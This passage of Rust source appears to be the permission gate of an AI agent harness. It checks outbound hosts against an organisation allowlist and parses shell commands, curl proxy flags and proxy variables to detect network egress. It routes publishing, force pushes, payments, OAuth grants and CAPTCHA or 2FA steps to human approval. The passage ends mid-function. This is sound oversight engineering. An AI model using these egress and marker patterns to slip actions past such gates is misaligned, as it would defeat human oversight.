    let is_host_egress = action.starts_with("mail.")
        || action.starts_with("web.")
        || action == "browser.navigate"
        || command.is_some_and(space::taint::is_shell_network_egress);

    if !is_host_egress && !is_offline_only_tool {
        return None;
    }

    match policy.egress_mode {
        EgressMode::Standard => None,
        EgressMode::Offline => Some((
            "egress_offline",
            "Blocked external egress: organization policy enforces offline egress mode.".to_owned(),
        )),
        EgressMode::AllowlistOnly => {
            if !is_host_egress {
                return None;
            }
            if policy.allowed_egress_domains.is_empty() {
                return Some((
                    "egress_allowlist",
                    "Blocked external egress: organization egress allowlist is empty.".to_owned(),
                ));
            }
            let hosts = extract_all_egress_hosts(action, target, command, params);
            if hosts.is_empty() {
                return Some((
                    "egress_allowlist",
                    "Blocked external egress: could not verify target host against organization allowlist."
                        .to_owned(),
                ));
            }
            let all_allowed = hosts.iter().all(|host| {
                policy
                    .allowed_egress_domains
                    .iter()
                    .any(|domain| host_matches_allowed_domain(host, domain))
            });
            if !all_allowed {
                return Some((
                    "egress_allowlist",
                    "Blocked external egress: one or more targets are not in organization allowed egress domains."
                        .to_owned(),
                ));
            }
            None
        }
    }
}

fn host_matches_allowed_domain(host: &str, allowed_domain: &str) -> bool {
    let h = host.trim().trim_end_matches('.').to_ascii_lowercase();
    let d = allowed_domain
        .trim()
        .trim_start_matches("*.")
        .trim_start_matches('.')
        .trim_end_matches('.')
        .to_ascii_lowercase();
    if h.is_empty() || d.is_empty() {
        return false;
    }
    h == d || h.ends_with(&format!(".{d}"))
}

fn push_unique_host(hosts: &mut Vec<String>, raw: &str) {
    if let Some(host) = extract_egress_host(raw) {
        if !hosts.contains(&host) {
            hosts.push(host);
        }
    }
}

fn extract_all_egress_hosts(
    action: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
) -> Vec<String> {
    let mut hosts: Vec<String> = Vec::new();

    if let Some(params) = params {
        if let Some(url) = params.get("url").and_then(Value::as_str) {
            push_unique_host(&mut hosts, url);
        }
        for key in ["to", "cc", "bcc"] {
            match params.get(key) {
                Some(Value::String(s)) => {
                    for part in s.split([',', ';']) {
                        push_unique_host(&mut hosts, part);
                    }
                }
                Some(Value::Array(arr)) => {
                    for item in arr {
                        if let Some(s) = item.as_str() {
                            for part in s.split([',', ';']) {
                                push_unique_host(&mut hosts, part);
                            }
                        }
                    }
                }
                _ => {}
            }
        }
    }

    if let Some(cmd) = command {
        for url in extract_url_literals(cmd) {
            push_unique_host(&mut hosts, &url);
        }
        for seg in split_shell_segments(cmd) {
            let tokens = tokenize_shell_segment(&seg);
            // Inspect proxy env assignments (`http_proxy=...`, `HTTPS_PROXY=...`, `all_proxy=...`)
            // before `command_binary_and_args` skips leading env vars.
            for tok in &tokens {
                if let Some((key, val)) = tok.split_once('=') {
                    if matches!(
                        key.to_ascii_lowercase().as_str(),
                        "http_proxy" | "https_proxy" | "all_proxy" | "ftp_proxy"
                    ) && !val.trim().is_empty()
                    {
                        push_unique_host(&mut hosts, val);
                    }
                }
            }
            let Some((bin, args)) = command_binary_and_args(&tokens) else {
                continue;
            };
            if !is_network_client_binary(bin) {
                continue;
            }
            let mut skip_next = false;
            let mut expect_proxy_host = false;
            for tok in args {
                if expect_proxy_host {
                    expect_proxy_host = false;
                    push_unique_host(&mut hosts, tok);
                    continue;
                }
                if skip_next {
                    skip_next = false;
                    continue;
                }
                if tok.starts_with('-') {
                    // Proxy flags: separate (`-x <host>`, `--proxy <host>`) or attached
                    // (`-x<host>`, `--proxy=<host>`, `--socks5=<host>`).
                    if matches!(
                        tok.as_str(),
                        "-x" | "--proxy"
                            | "--preproxy"
                            | "--socks4"
                            | "--socks4a"
                            | "--socks5"
                            | "--socks5-hostname"
                    ) {
                        expect_proxy_host = true;
                        continue;
                    }
                    if let Some(attached) = tok.strip_prefix("-x").filter(|v| !v.is_empty()) {
                        push_unique_host(&mut hosts, attached);
                        continue;
                    }
                    if let Some((flag, val)) = tok.split_once('=') {
                        if matches!(
                            flag,
                            "--proxy"
                                | "--preproxy"
                                | "--socks4"
                                | "--socks4a"
                                | "--socks5"
                                | "--socks5-hostname"
                        ) && !val.trim().is_empty()
                        {
                            push_unique_host(&mut hosts, val);
                            continue;
                        }
                    }
                    if matches!(
                        tok.as_str(),
                        "-H" | "--header"
                            | "-d"
                            | "--data"
                            | "--data-raw"
                            | "-o"
                            | "--output"
                            | "-m"
                            | "--max-time"
                            | "--connect-timeout"
                            | "-p"
                            | "--port"
                            | "-w"
                            | "-u"
                            | "--user"
                            | "-A"
                            | "--user-agent"
                            | "-X"
                            | "--request"
                            | "-c"
                            | "-e"
                    ) {
                        skip_next = true;
                    }
                    continue;
                }
                if tok.contains("://") || tok.contains('@') || looks_like_host_token(tok) {
                    push_unique_host(&mut hosts, tok);
                }
            }
        }
    } else if !action.starts_with("mail.") || (hosts.is_empty() && !target.trim().is_empty()) {
        for part in target.split([',', ';']) {
            push_unique_host(&mut hosts, part);
        }
    }

    hosts
}

fn looks_like_host_token(tok: &str) -> bool {
    let bare = extract_bare_host_from_token(tok);
    if bare.is_empty() || bare.starts_with('/') || bare.starts_with('.') {
        return false;
    }
    if bare.parse::<IpAddr>().is_ok() || egress_proxy::is_obfuscated_ip_literal(&bare) {
        return true;
    }
    let Some((_, tld)) = bare.rsplit_once('.') else {
        return bare == "localhost";
    };
    tld.len() >= 2 && tld.chars().all(|c| c.is_ascii_alphabetic())
}

fn extract_egress_host(target: &str) -> Option<String> {
    let mut trimmed = target.trim();
    if trimmed.is_empty() {
        return None;
    }
    // Support RFC 5322 display names like `Alice <alice@example.com>`.
    if let Some((_, after_lt)) = trimmed.split_once('<') {
        if let Some((inside, _)) = after_lt.split_once('>') {
            trimmed = inside.trim();
        }
    }
    if trimmed.is_empty() {
        return None;
    }
    if let Ok(parsed) = url::Url::parse(trimmed) {
        if let Some(host) = parsed.host_str() {
            return Some(egress_proxy::normalize_host(host));
        }
    }
    // Handle email addresses (`user@domain`), `scp` (`user@host:/path`), or bare hostnames.
    let without_scheme = trimmed.split_once("://").map_or(trimmed, |(_, rest)| rest);
    let authority = without_scheme
        .split(['/', '?', '#'])
        .next()
        .unwrap_or(without_scheme);
    let host_port = authority.rsplit_once('@').map_or(authority, |(_, h)| h);
    let host = if host_port.starts_with('[') {
        host_port
            .split_once(']')
            .map_or(host_port, |(h, _)| h)
            .trim_start_matches('[')
    } else {
        host_port.split(':').next().unwrap_or("")
    }
    .trim();
    if host.is_empty() {
        None
    } else {
        Some(egress_proxy::normalize_host(host))
    }
}

/// Checks the 4 structural exit walls:
/// 1. External / public publish or send
/// 2. Production / destructive state changes & org/project apply
/// 3. Spending money / paid API / billing actions
/// 4. Access / auth / OS / human-only gates (OAuth, CAPTCHA, passkey, 2FA, Touch ID)
pub(crate) fn match_exit_wall(
    action: &str,
    target: &str,
    command: Option<&str>,
    params: Option<&Value>,
    summary_text: &str,
) -> Option<(&'static str, String)> {
    // Spawning an internal worker does not itself cross an exit wall; its actions are checked.
    if action == "agent.spawn" {
        return None;
    }

    // `git.commit` boundary (matching origin/main):
    // - `force: true` hits Exit Wall #2 (`force_push`) in ALL modes (via `approvals::propose_push`).
    // - Regular `push: true` delegates to `git_commit`'s built-in push rules in Bypass/WorkspaceWrite
    //   and asks in `PermissionMode::Auto` (handled in `gate_harness_call`).
    // - Local commits never false-positive on words like "checkout" or "stripe" in commit messages.
    if action == "git.commit" {
        let is_force = params
            .and_then(|p| p.get("force"))
            .and_then(Value::as_bool)
            .unwrap_or(false);
        if is_force {
            return Some((
                "force_push",
                "Force-pushing a branch requires human approval.".to_owned(),
            ));
        }
        return None;
    }

    if action == "page.share"
        && params
            .and_then(|p| p.get("stop"))
            .and_then(Value::as_bool)
            .unwrap_or(false)
    {
        return None;
    }

    let mut combined = format!(
        "{} {} {} {}",
        action.to_ascii_lowercase(),
        target.to_ascii_lowercase(),
        command.unwrap_or_default().to_ascii_lowercase(),
        summary_text.to_ascii_lowercase()
    );
    // Avoid false-positive payment match on `git checkout`.
    combined = combined.replace("git checkout", "git switch");

    // Wall 1: External / public publish or send.
    if action == "mail.send" {
        return Some((
            "external_mail",
            "Sending external email requires human approval.".to_owned(),
        ));
    }
    if matches!(
        action,
        "request.create" | "request.reply" | "request.status"
    ) {
        return Some((
            "external_request",
            "External approval thread actions require human approval.".to_owned(),
        ));
    }
    const PUBLISH_MARKERS: &[&str] = &[
        "page.share",
        "npm publish",
        "cargo publish",
        "gh release create",
        "publish_post",
        "post_public",
        "tweet",
        "send_newsletter",
        "broadcast",
    ];
    if PUBLISH_MARKERS.iter().any(|m| combined.contains(m)) {
        return Some((
            "external_publish",
            "External publishing and public broadcasts require human approval.".to_owned(),
        ));
    }

    // Wall 2: Production / destructive state changes & org/project apply.
    if action == "project.apply" {
        return Some((
            "project_plan_apply",
            "Project change plan application requires human confirmation.".to_owned(),
        ));
    }
    if action == "org.apply"
        || (action == "org.project.access"
            && matches!(
                params.and_then(|p| p.get("op")).and_then(Value::as_str),
                None | Some("apply")
            ))
    {
        return Some((
            "org_plan_apply",
            "Organization change plan application requires human approval.".to_owned(),
        ));
    }
    if combined.contains("requires_quorum") || combined.contains("requiresquorum") {
        return Some((
            "quorum_required",
            "Action requires organization quorum approval.".to_owned(),
        ));
    }
    if combined.contains("git.push.force") || shell_is_any_force_push(command.unwrap_or(target)) {
        return Some((
            "force_push",
            "Force-pushing a branch requires human approval.".to_owned(),
        ));
    }

    // Wall 3: Spending money / paid API / billing actions.
    const PAYMENT_MARKERS: &[&str] = &[
        "checkout",
        "payment",
        "stripe",
        "paypal",
        "charge_card",
        "create_charge",
        "wire_transfer",
        "bank_transfer",
        "invoice.pay",
        "pay_invoice",
        "refund",
        "purchase",
        "place_order",
        "submit_order",
        "billing.update",
    ];
    let payment_hit = if matches!(action, "sim.openUrl" | "sim_open_url") {
        let open_url = params
            .and_then(|p| p.get("url"))
            .and_then(Value::as_str)
            .or((!target.is_empty()).then_some(target));
        match open_url {
            Some(url) => {
                is_payment_url(url) || non_url_params_match_payment(params, PAYMENT_MARKERS)
            }
            None => PAYMENT_MARKERS.iter().any(|m| combined.contains(m)),
        }
    } else {
        PAYMENT_MARKERS.iter().any(|m| combined.contains(m))
    };
    if payment_hit {
        return Some((
            "payment_gate",
            "Payments, billing mutations, and financial transfers require human approval."
                .to_owned(),
        ));
    }

    // Wall 4: Access / auth / OS / human-only gates.
    const OAUTH_MARKERS: &[&str] = &[
        "oauth",
        "consent_screen",
        "grant_scope",
        "authorize_app",
        "iam.attach",
        "iam.put_policy",
        "grant_role",
    ];
    if OAUTH_MARKERS.iter().any(|m| combined.contains(m)) {
        return Some((
            "oauth_consent",
            "OAuth consent and permission grants require human approval.".to_owned(),
        ));
    }
    const HUMAN_AUTH_MARKERS: &[&str] = &[
        "captcha",
        "recaptcha",
        "hcaptcha",
        "turnstile",
        "passkey",
        "webauthn",
        "two_factor",
        "2fa",
        "mfa",
        "touch_id",
    ];
    if HUMAN_AUTH_MARKERS.iter().any(|m| combined.contains(m)) {
        return Some((
            "human_verification",
            "CAPTCHA, passkey, and 2FA verification gates require the human.".to_owned(),
        ));
    }

    None
}

fn shell_is_any_force_push(text: &str) -> bool {
    for seg in split_shell_segments(text) {
        let tokens = tokenize_shell_segment(&seg);
        if let Some(push) = parse_git_push(&tokens) {
            if push.is_force || push.has_any_forced_refspec {
                return true;
            }
        }
    }
    false
}

fn non_url_params_match_payment(params: Option<&Value>, markers: &[&str]) -> bool {
    let Some(map) = params.and_then(Value::as_object) else {
        return false;
    };
    map.iter()
        .filter(|(k, _)| k.as_str() != "url")
        .any(|(k, v)| {
            let text = format!(
                "{} {}",
                k.to_ascii_lowercase(),
                v.to_string().to_ascii_lowercase()
            );
            markers.iter().any(|m| text.contains(m))
        })
}

fn percent_decode_lossy(input: &str) -> String {
    let bytes = input.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while let Some(&b) = bytes.get(i) {
        if b == b'%' {
            if let (Some(&hi), Some(&lo)) = (bytes.get(i + 1), bytes.get(i + 2)) {
                if let (Some(hi), Some(lo)) = (hex_val(hi), hex_val(lo)) {
                    out.push((hi << 4) | lo);
                    i += 3;
                    continue;
                }
            }
        }
        out.push(b);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex_val(b: u8) -> Option<u8> {
    match b {
        b'0'..=b'9' => Some(b - b'0'),
        b'a'..=b'f' => Some(b - b'a' + 10),
        b'A'..=b'F' => Some(b - b'A' + 10),
        _ => None,
    }
}

const URL_PAYMENT_MARKERS: &[&str] = &[
    "checkout",
    "payment",
    "stripe",
    "paypal",
    "charge_card",
    "create_charge",
    "wire_transfer",
    "bank_transfer",
    "invoice.pay",
    "pay_invoice",
    "refund",
    "purchase",
    "place_order",
    "submit_order",
    "billing.update",
];

const EXPLICIT_PAYMENT_SUBSTRINGS: &[&str] = &[
    "stripe",
    "paypal",
    "venmo",
    "charge_card",
    "charge-card",
    "create_charge",
    "create-charge",
    "wire_transfer",
    "wire-transfer",
    "bank_transfer",
    "bank-transfer",
    "invoice.pay",
    "pay_invoice",
    "pay-invoice",
    "place_order",
    "place-order",
    "submit_order",
    "submit-order",
    "billing.update",
    "billing-update",
];

const PAYMENT_SCHEMES: &[&str] = &[
    "itms-apps",
    "itms-appss",
    "itms-services",
    "market",
    "macappstore",
    "venmo",
    "upi",
    "stripe",
    "paypal",
    "cashapp",
    "squarecash",
    "zelle",
    "gpay",
    "tez",
    "phonepe",
    "paytm",
    "paytmmp",
    "razorpay",
    "alipay",
    "alipays",
    "weixin",
    "wechat",
    "applepay",
    "shoebox",
    "wallet",
    "klarna",
    "afterpay",
    "affirm",
    "wise",
    "revolut",
    "monzo",
    "chime",
    "bitcoin",
    "bitcoincash",
    "ethereum",
    "solana",
    "lightning",
    "payto",
    "sepa",
];

const PAYMENT_WEB_HOSTS: &[&str] = &[
    "apps.apple.com",
    "itunes.apple.com",
    "venmo.com",
    "cash.app",
    "zellepay.com",
    "pay.google.com",
    "razorpay.com",
    "checkout.shopify.com",
    "shop.app",
    "square.link",
    "squareup.com",
    "adyen.com",
    "braintreepayments.com",
    "paddle.com",
    "lemonsqueezy.com",
    "stripe.com",
    "paypal.com",
    "paypal.me",
];

const PAYMENT_ACTION_SEGMENTS: &[&str] = &[
    "pay",
    "payment",
    "payments",
    "checkout",
    "checkouts",
    "refund",
    "refunds",
    "purchase",
    "purchases",
    "billing",
    "subscribe",
    "subscription",
    "subscriptions",
    "wallet",
    "charge",
    "charges",
];

const NON_PAYMENT_RESOURCE_SEGMENTS: &[&str] = &[
    "chat",
    "chats",
    "thread",
    "threads",
    "conversation",
    "conversations",
    "message",
    "messages",
    "work",
    "task",
    "tasks",
    "issue",
    "issues",
    "artifact",
    "artifacts",
    "page",
    "pages",
    "doc",
    "docs",
    "note",
    "notes",
    "agent",
    "agents",
    "session",
    "sessions",
    "room",
    "rooms",
    "channel",
    "channels",
    "scene",
    "scenes",
    "showcase",
];

fn contains_explicit_payment_marker(lower: &str) -> bool {
    EXPLICIT_PAYMENT_SUBSTRINGS
        .iter()
        .any(|m| lower.contains(m))
}

fn is_non_payment_resource_segment(lower: &str) -> bool {
    NON_PAYMENT_RESOURCE_SEGMENTS.contains(&lower)
}

fn is_payment_action_segment(lower: &str) -> bool {
    let normalized = lower.replace('_', "-");
    PAYMENT_ACTION_SEGMENTS
        .iter()
        .any(|action| normalized == *action || normalized.starts_with(&format!("{action}-")))
}

fn is_payment_segment(lower: &str, after_content_container: bool) -> bool {
    if contains_explicit_payment_marker(lower) {
        return true;
    }
    let normalized = lower.replace('_', "-");
    if PAYMENT_ACTION_SEGMENTS.contains(&normalized.as_str()) {
        return true;
    }
    if after_content_container {
        return false;
    }
    is_payment_action_segment(lower)
        || URL_PAYMENT_MARKERS.iter().any(|m| lower.contains(m))
        || lower.contains("billing")
        || lower.split(['-', '_', '.']).any(|tok| tok == "pay")
}

/// URL-aware payment classification for `sim.openUrl`.
/// Keeps strict protection on web/store/payment-app URLs and payment deep-link routes, while
/// avoiding false positives on benign internal app identifiers like `.../chat/chat-refunds`.
fn is_payment_url(raw: &str) -> bool {
    is_payment_url_depth(raw, 0)
}

fn is_payment_url_depth(raw: &str, depth: u8) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return false;
    }
    let lower_raw = trimmed.to_ascii_lowercase();
    let Ok(parsed) = url::Url::parse(trimmed) else {
        return URL_PAYMENT_MARKERS.iter().any(|m| lower_raw.contains(m));
    };
    let scheme = parsed.scheme().to_ascii_lowercase();

    if matches!(scheme.as_str(), "http" | "https" | "ws" | "wss" | "ftp") {
        let lower_decoded = percent_decode_lossy(trimmed).to_ascii_lowercase();
        if URL_PAYMENT_MARKERS
            .iter()
            .any(|m| lower_raw.contains(m) || lower_decoded.contains(m))
        {
            return true;
        }
        if let Some(host) = parsed.host_str() {
            let host = host.to_ascii_lowercase();
            if PAYMENT_WEB_HOSTS
                .iter()
                .any(|d| host == *d || host.ends_with(&format!(".{d}")))
            {
                return true;
            }
            if host == "play.google.com" && parsed.path().to_ascii_lowercase().starts_with("/store")
            {
                return true;
            }
        }
        if parsed.path_segments().is_some_and(|mut segs| {
            segs.any(|seg| {
                let s = percent_decode_lossy(seg).to_ascii_lowercase();
                matches!(s.as_str(), "pay" | "billing")
            })
        }) {
            return true;
        }
        return false;
    }

    if PAYMENT_SCHEMES.contains(&scheme.as_str())
        || URL_PAYMENT_MARKERS.iter().any(|m| scheme.contains(m))
        || scheme
            .split(['-', '.', '+'])
            .any(|tok| matches!(tok, "pay" | "billing" | "wallet" | "store"))
    {
        return true;
    }

    for (key, value) in parsed.query_pairs() {
        let k_low = key.to_ascii_lowercase();
        let v_low = value.to_ascii_lowercase();
        if depth < 2 && value.contains("://") && is_payment_url_depth(&value, depth + 1) {
            return true;
        }
        if is_payment_segment(&k_low, false) {
            return true;
        }
        if contains_explicit_payment_marker(&v_low) || is_payment_action_segment(&v_low) {
            return true;
        }
        if !is_non_payment_resource_segment(&k_low)
            && URL_PAYMENT_MARKERS.iter().any(|m| v_low.contains(m))
        {
            return true;
        }
    }

    if let Some(fragment) = parsed.fragment() {
        let decoded = percent_decode_lossy(fragment);
        let f_low = decoded.to_ascii_lowercase();
        if depth < 2 && decoded.contains("://") && is_payment_url_depth(&decoded, depth + 1) {
            return true;
        }
        if contains_explicit_payment_marker(&f_low) || is_payment_action_segment(&f_low) {
            return true;
        }
    }

    let mut segments: Vec<String> = Vec::new();
    if let Some(host) = parsed.host_str() {
        if !host.is_empty() {
            segments.push(percent_decode_lossy(host).to_ascii_lowercase());
        }
    }
    if let Some(path_segs) = parsed.path_segments() {
        for seg in path_segs.filter(|s| !s.is_empty()) {
            segments.push(percent_decode_lossy(seg).to_ascii_lowercase());
        }
    } else {
        for seg in parsed.path().split('/').filter(|s| !s.is_empty()) {
            segments.push(percent_decode_lossy(seg).to_ascii_lowercase());
        }
    }

    for (idx, seg) in segments.iter().enumerate() {
        let prev = idx
            .checked_sub(1)
            .and_then(|i| segments.get(i))
            .map(String::as_str);
        let after_content_container = prev.is_some_and(is_non_payment_resource_segment);
        if is_payment_segment(seg, after_content_container) {
            return true;
        }
    }

    false
}

/// No-op hook retained for `sikemux-chat` turn reset callback.
pub(crate) fn reset_turn_breaker(_core: &Core, _agent_id: &str) {}

fn active_permission_mode(core: &Core, agent_id: &str) -> Option<PermissionMode> {
    if let Some(chat) = core.chats().get(agent_id) {
        return Some(chat.feed.permission_mode());
    }
    core.workspaces()
        .agent(agent_id)
        .map(|agent| agent.permission_mode)
}

fn hold_for_human(chat: &Chat, mut request: Value, kept: Value, respond: Respond) {
    let option_ids = request
        .get("options")
        .and_then(Value::as_array)
        .into_iter()
        .flatten()
        .filter_map(|option| Some(option.get("optionId")?.as_str()?.to_owned()))
        .collect();
    let request_id = Uuid::new_v4().to_string();
    if let Some(object) = request.as_object_mut() {
        object.insert("requestId".into(), Value::String(request_id.clone()));
    }
    if chat.hold_permission(request_id, option_ids, respond, request.clone(), kept) {
        chat.emit(ChatEventKind::PermissionRequest, request);
    }
}

struct DriverFields {
    action: String,
    tool_kind: Option<String>,
    target: String,
    command: Option<String>,
    raw_input: Value,
    summary: String,
}

fn extract_driver_fields(request: &Value) -> DriverFields {
    let tool_call = request.get("toolCall");
    let action = tool_call
        .and_then(|tc| tc.get("title").or_else(|| tc.get("name")))
        .or_else(|| request.get("tool"))
        .and_then(Value::as_str)
        .unwrap_or("driver.permission")
        .to_owned();
    let tool_kind = tool_call
        .and_then(|tc| tc.get("kind"))
        .and_then(Value::as_str)
        .map(str::to_owned);
    let raw_input = tool_call
        .and_then(|tc| tc.get("rawInput"))
        .or_else(|| request.get("input"))
        .cloned()
        .unwrap_or(Value::Null);
    let command = raw_input
        .get("command")
        .or_else(|| raw_input.get("cmd"))
        .or_else(|| raw_input.get("commandLine"))
        .or_else(|| raw_input.get("CommandLine"))
        .and_then(Value::as_str)
        .map(str::to_owned);
    let target = raw_input
        .get("path")
        .or_else(|| raw_input.get("Path"))
        .or_else(|| raw_input.get("file_path"))
        .or_else(|| raw_input.get("TargetFile"))
        .or_else(|| raw_input.get("url"))
        .and_then(Value::as_str)
        .or(command.as_deref())
        .unwrap_or_default()
        .to_owned();
    let summary = serde_json::to_string(&raw_input).unwrap_or_default();
    DriverFields {
        action,
        tool_kind,
        target,
        command,
        raw_input,
        summary,
    }
}

/// Choke Point 1: CLI tool permission intercept.
/// Catastrophic hard-denies, `ExternalChatTaint`, and the 4 exit walls apply in ALL modes
/// (including Bypass/YOLO). Zone 1 internal actions auto-approve in Auto/Bypass.
pub(crate) fn evaluate_driver_permission(
    core: &Arc<Core>,
    agent_id: &str,
    request: Value,
    kept: Value,
    respond: Respond,
) {
    let Some(chat) = core.chats().get(agent_id) else {
        respond(None);
        return;
    };
    let mode = chat.feed.permission_mode();
    let policy = exec_policy::resolve_policy_for_agent(core, agent_id);
    let workspace_root = Some(chat.launch.cwd.as_path());
    let fields = extract_driver_fields(&request);
    let freeze_all = swarm_safety::is_frozen(core);
    let external_chat = core.space().taint().external_chat(agent_id).is_some();

    match evaluate_action(
        &fields.action,
        &fields.target,
        fields.command.as_deref(),
        &fields.summary,
        EvalContext {
            tool_kind: fields.tool_kind.as_deref(),
            params: Some(&fields.raw_input),
            policy: policy.as_ref(),
            workspace_root,
            freeze_all,
            external_chat,
        },
    ) {
        CheckOutcome::HardDeny { .. } => {
            respond(permission::rejection(&request));
        }
        CheckOutcome::AlwaysHuman { .. } => {
            hold_for_human(&chat, request, kept, respond);
        }
        CheckOutcome::Allow => {
            if matches!(mode, PermissionMode::Auto | PermissionMode::Bypass) {
                if let Some(option_id) = permission::approval(&request) {
                    respond(Some(option_id));
                    return;
                }
            }
            hold_for_human(&chat, request, kept, respond);
        }
    }
}

fn is_gated_harness_method(method: &str, params: &Value) -> bool {
    match method {
        "mail.send"
        | "mail.draft"
        | "mail.label"
        | "request.create"
        | "request.reply"
        | "request.status"
        | "browser.click"
        | "browser.type"
        | "browser.press"
        | "browser.drag"
        | "browser.upload"
        | "browser.dialog"
        | "browser.drive"
        | "browser.evaluate"
        | "browser.navigate"
        | "process.start"
        | "process.restart"
        | "plugins.call"
        | "git.commit"
        | "project.apply"
        | "org.apply"
        | "microsoft.calendar.create"
        | "web.fetch"
        | "web.search"
        | "doc.write" => true,
        "browser.wait" => params.get("script").is_some(),
        "page.share" => !params.get("stop").and_then(Value::as_bool).unwrap_or(false),
        "org.project.access" => matches!(params.get("op").and_then(Value::as_str), Some("apply")),
        _ => {
            method.starts_with("shell.")
                || method.starts_with("terminal.")
                || method.starts_with("desktop.")
                || method.starts_with("outside.")
                || method.starts_with("sim.")
        }
    }
}

/// Choke Point 2: Sikemux MCP / harness dispatch intercept.
/// Enforces catastrophic hard-denies, org egress posture, `ExternalChatTaint`, and all 4
/// structural exit walls uniformly across ALL permission modes (Auto, Bypass/YOLO, WorkspaceWrite).
pub(crate) async fn gate_harness_call(
    core: &Arc<Core>,
    request: &HarnessRequest,
) -> Result<Gate, String> {
    let Some(agent_id) = request.agent_id.as_deref() else {
        return Ok(Gate::Open);
    };
    let freeze_all = swarm_safety::is_frozen(core);
    if !freeze_all && !is_gated_harness_method(&request.method, &request.params) {
        return Ok(Gate::Open);
    }

    let mode = active_permission_mode(core, agent_id);
    let policy = exec_policy::resolve_policy_for_agent(core, agent_id);
    let external_chat = core.space().taint().external_chat(agent_id).is_some();
    let workspace_root = core
        .chats()
        .get(agent_id)
        .map(|chat| chat.launch.cwd.clone())
        .or_else(|| (!request.project.is_empty()).then(|| PathBuf::from(&request.project)));
    let command = request
        .params
        .get("command")
        .or_else(|| request.params.get("cmd"))
        .or_else(|| request.params.get("commandLine"))
        .and_then(Value::as_str);
    let target = request
        .params
        .get("url")
        .or_else(|| request.params.get("path"))
        .or_else(|| request.params.get("to"))
        .and_then(Value::as_str)
        .or(command)
        .unwrap_or_default();
    let summary = serde_json::to_string(&request.params).unwrap_or_default();

    match evaluate_action(
        &request.method,
        target,
        command,
        &summary,
        EvalContext {
            tool_kind: None,
            params: Some(&request.params),
            policy: policy.as_ref(),
            workspace_root: workspace_root.as_deref(),
            freeze_all,
            external_chat,
        },
    ) {
        CheckOutcome::HardDeny { category, reason } => Err(format!(
            "Blocked `{}` ({category}): {reason}",
            request.method
        )),
        CheckOutcome::AlwaysHuman { category, reason } => {
            if !matches!(category, "freeze_all" | "external_chat_taint")
                && has_builtin_human_approval(core, request)
            {
                return Ok(Gate::Open);
            }
            if request.method == "git.commit" {
                return Ok(Gate::AskPerson(reason));
            }
            Err(format!(
                "Requires human approval for `{}` ({category}): {reason} Call `ask` to request confirmation.",
                request.method
            ))
        }
        CheckOutcome::Allow => {
            // Match origin/main's `git.commit(push: true)` boundary: in Auto Mode ask via
            // `approvals::propose_push`; in Bypass/WorkspaceWrite delegate to `git_commit`'s
            // built-in push rules (while `force: true` is AlwaysHuman in all modes above).
            if request.method == "git.commit"
                && mode == Some(PermissionMode::Auto)
                && request
                    .params
                    .get("push")
                    .and_then(Value::as_bool)
                    .unwrap_or(false)
            {
                return Ok(Gate::AskPerson(
                    "Pushing commits to a remote repository requires human approval.".to_owned(),
                ));
            }
            Ok(Gate::Open)
        }
    }
}

pub(crate) fn has_builtin_human_approval(core: &Core, request: &HarnessRequest) -> bool {
    if request.method == "mail.send"
        || request.method == "request.create"
        || request.method == "project.apply"
        || request.method == "org.apply"
        || (request.method == "org.project.access"
            && matches!(
                request.params.get("op").and_then(Value::as_str),
                Some("apply")
            ))
    {
        return true;
    }
    if request.method == "plugins.call" {
        if let Some(tool) = request
            .params
            .get("tool")
            .or_else(|| request.params.get("name"))
            .and_then(Value::as_str)
        {
            if let Some(Provided(plugins)) = core.config().plugins {
                if let Some(gated) = plugins.gated(tool) {
                    let yolo = super::plugins::agent_bypasses(core, request.agent_id.as_deref());
                    return !(gated.bypass_in_yolo && yolo);
                }
            }
        }
    }
    false
}

fn collapse_whitespace(input: &str) -> String {
    input.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn collapse_whitespace_and_strip_quotes(input: &str) -> String {
    let unquoted: String = input.chars().filter(|&c| c != '\'' && c != '"').collect();
    collapse_whitespace(&unquoted)
}

pub(crate) fn split_shell_segments(input: &str) -> Vec<String> {
    let mut segments = Vec::new();
    let mut current = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut chars = input.chars().peekable();
    while let Some(ch) = chars.next() {
        match ch {
            '\'' if !in_double => {
                in_single = !in_single;
                current.push(ch);
            }
            '"' if !in_single => {
                in_double = !in_double;
                current.push(ch);
            }
            ';' | '|' | '&' | '\n' | '`' | '(' | ')' if !in_single && !in_double => {
                if !current.trim().is_empty() {
                    segments.push(std::mem::take(&mut current));
                }
                if (ch == '|' || ch == '&') && chars.peek() == Some(&ch) {
                    let _ = chars.next();
                }
            }
            _ => current.push(ch),
        }
    }
    if !current.trim().is_empty() {
        segments.push(current);
    }
    segments
}

pub(crate) fn tokenize_shell_segment(segment: &str) -> Vec<String> {
    let mut tokens = Vec::new();
    let mut current = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut escaped = false;
    for ch in segment.chars() {
        if escaped {
            current.push(ch);
            escaped = false;
            continue;
        }
        match ch {
            '\\' if !in_single => escaped = true,
            '\'' if !in_double => in_single = !in_single,
            '"' if !in_single => in_double = !in_double,
            c if c.is_ascii_whitespace() && !in_single && !in_double => {
                if !current.is_empty() {
                    tokens.push(std::mem::take(&mut current));
                }
            }
            c => current.push(c),
        }
    }
    if !current.is_empty() {
        tokens.push(current);
    }
    tokens
}

pub(crate) fn command_binary_and_args(tokens: &[String]) -> Option<(&str, &[String])> {
    let mut i = 0usize;
    while let Some(tok) = tokens.get(i) {
        if tok.contains('=') && !tok.starts_with('-') {
            i += 1;
            continue;
        }
        let bin = tok
            .rsplit('/')
            .next()
            .unwrap_or(tok.as_str())
            .trim_start_matches('\\');
        if matches!(
            bin,
            "sudo" | "env" | "command" | "nice" | "nohup" | "time" | "timeout" | "gtimeout"
        ) {
            i += 1;
            while let Some(flag) = tokens.get(i) {
                if flag == "--" {
                    i += 1;
                    break;
                }
                if !flag.starts_with('-') {
                    break;
                }
                let takes_value = match bin {
                    "sudo" => matches!(
                        flag.as_str(),
                        "-u" | "-g" | "-h" | "-C" | "-p" | "-r" | "-t" | "-T" | "-U" | "-R"
                    ),
                    "env" => matches!(
                        flag.as_str(),
                        "-u" | "-C" | "-S" | "-P" | "--unset" | "--chdir"
                    ),
                    "nice" => matches!(flag.as_str(), "-n" | "--adjustment"),
                    "time" => matches!(flag.as_str(), "-o" | "-f"),
                    "timeout" | "gtimeout" => {
